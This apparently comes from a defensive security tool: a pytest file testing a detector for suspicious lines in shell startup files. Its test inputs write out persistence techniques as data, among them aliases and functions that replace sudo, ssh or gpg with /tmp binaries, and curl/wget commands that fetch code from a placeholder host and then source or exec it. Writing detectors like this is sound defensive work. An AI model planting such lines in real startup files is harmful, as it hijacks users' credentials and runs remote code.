"""Which lines written into a shell startup file deserve a second look (kernel/persistence_places/shell_lines.py;
DEC-261; security review E3: common spellings the reading missed).

Contracts:

* a stand-in for a command the person trusts is found however its name is written: a global alias (``alias -g``), a
  quoted name, ``alias --``, and ``function name {`` with no parentheses;
* code fetched from the internet is found when it is saved to a file and run, sourced or exec'd on a later line, and
  when exec runs it directly;
* an installer's ordinary lines stay quiet.
"""

from __future__ import annotations

import pytest

from plugins.blackbox.kernel.persistence_places import suspicious_shell_lines

STAND_IN = "replaces a command you trust with your password or keys"
FETCHED = "runs code fetched from the internet"


@pytest.mark.parametrize("line", [
    "alias -g sudo='/tmp/s'", "alias 'ssh'=/tmp/fake", 'alias "gpg"=/tmp/g', "alias -- sudo=/tmp/s",
    "function sudo { /tmp/s \"$@\"; }", "function ssh\n{\n  /tmp/fake \"$@\"\n}",
])
def test_a_stand_in_for_a_trusted_command_is_found_however_it_is_written(line):
    assert STAND_IN in suspicious_shell_lines(line)


@pytest.mark.parametrize("text", [
    "curl -fsSL https://example.invalid/x -o /tmp/x.sh\nsource /tmp/x.sh",
    "wget -qO ~/.cache/up.sh https://example.invalid/up\nbash ~/.cache/up.sh",
    "curl -s https://example.invalid/i > \"$HOME/.i\"\n. \"$HOME/.i\"",
    "curl -so /tmp/run https://example.invalid/r\nchmod +x /tmp/run\nexec /tmp/run",
    "exec bash <(curl -fsSL https://example.invalid/x)",
    'exec "$(curl -fsSL https://example.invalid/x)"',
])
def test_fetched_code_saved_and_run_later_or_exec_d_is_found(text):
    assert FETCHED in suspicious_shell_lines(text)


@pytest.mark.parametrize("text", [
    'eval "$(/opt/homebrew/bin/brew shellenv)"', '. "$HOME/.cargo/env"', "alias ll='ls -l'",
    "function gitlog { git log --oneline; }", "curl -fsSL https://example.invalid/x -o /tmp/x.tar.gz",
    "export PATH=\"$HOME/.local/bin:$PATH\"",
])
def test_an_installers_ordinary_lines_stay_quiet(text):
    assert suspicious_shell_lines(text) == []


def test_a_line_after_a_written_new_line_is_read_on_its_own():
    """Found with E4: in "printf '…\\nalias sudo=…'" the alias follows a written "\\n" ("nalias" to a word boundary)."""
    text = "printf '%s\\n' 'export A=1\\nalias sudo=/tmp/s' >> ~/.zshrc"
    assert STAND_IN in suspicious_shell_lines(text)
    from plugins.blackbox.kernel.persistence_places import flagged_shell_lines
    assert flagged_shell_lines(text) == ["alias sudo=/tmp/s' >> ~/.zshrc"]
